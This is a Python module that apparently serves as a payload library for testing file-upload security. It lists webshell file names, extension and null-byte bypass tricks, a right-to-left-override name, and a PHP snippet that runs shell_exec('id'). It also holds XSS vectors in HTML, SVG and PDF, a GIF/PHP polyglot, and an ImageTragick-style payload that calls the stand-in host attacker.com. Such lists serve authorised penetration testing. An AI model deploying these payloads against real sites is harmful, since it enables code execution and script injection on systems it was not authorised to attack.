# payloads/upload.py
"""
Advanced File Upload Payloads (Enterprise-grade)
- Covers dangerous extensions, polyglots, double extensions, MIME type tricks,
  image/polyglot payloads, and minimal non-destructive shell/XSS content.
- Goal: test validation, sanitization, and upload security across environments.
"""

upload_payloads = {
    "filenames": [
        # Common webshell extensions
        "shell.php",
        "shell.phtml",
        "shell.php3",
        "shell.php5",
        "shell.asp",
        "shell.aspx",
        "shell.jsp",
        "shell.jsf",
        "shell.cfm",
        "shell.pl",
        "shell.rb",
        "shell.py",

        # Dangerous HTML/script
        "xss.html",
        "exploit.svg",
        "payload.xml",

        # Double extensions
        "image.jpg.php",
        "avatar.png.asp",
        "file.gif.jsp",
        "doc.pdf.js",
        "shell.asp;.jpg",       # IIS parsing trick
        "test.php%00.jpg",      # Null byte bypass
        "evil.php..jpg",        # Double dot trick

        # Case variations
        "shell.PHp",
        "script.AsP",
        "evil.JSp",

        # Unicode tricks
        "shell.php\u202Ecod.exe",   # RTL override
        "file.jp\x00g",             # Embedded null
    ],

    "contents": [
        # Non-destructive minimal PHP
        "<?php echo 'UPLOAD_OK'; ?>",
        "<?php echo shell_exec('id'); ?>",

        # XSS vector
        "<script>alert('UPLOAD_XSS')</script>",

        # GIF polyglot
        "GIF89a<?php echo 'GIF_PHP_OK'; ?>",

        # SVG with JS
        "<svg/onload=alert('SVG_XSS')>",

        # PDF polyglot with JS (non-destructive)
        "%PDF-1.3\n1 0 obj<</OpenAction<</JS(alert('PDF_XSS'))>>>>\nendobj\ntrailer<<>>\n%%EOF",

        # HTML disguised as text
        "data:text/html,<script>alert('HTML_XSS')</script>",
    ],

    "mime_types": [
        "application/x-php",
        "application/x-aspx",
        "application/x-jsp",
        "application/javascript",
        "application/x-sh",
        "text/html",
        "text/plain",
        "image/jpeg",
        "image/png",
        "image/gif",
        "application/pdf",
        "application/octet-stream",   # generic bypass
    ],

    "imagetricks": [
        # Polyglot (valid image + PHP)
        "GIF89a\n<?php echo 'IMG_PHP'; ?>",

        # Fake EXIF payload (ImageMagick “ImageTragick” style)
        "push graphic-context\nviewbox 0 0 640 480\nfill 'url(https://attacker.com/x)'\npop graphic-context",

        # Malicious SVG with embedded JS
        "<svg><script>alert('SVG_PAYLOAD')</script></svg>",
    ]
}


def get_upload_payloads(category: str = None):
    """
    Retrieve upload payloads by category.
    :param category: optional category ('filenames', 'contents', 'mime_types', 'imagetricks')
    :return: list of payloads
    """
    if category and category in upload_payloads:
        return upload_payloads[category]
    return [p for cat in upload_payloads.values() for p in cat]
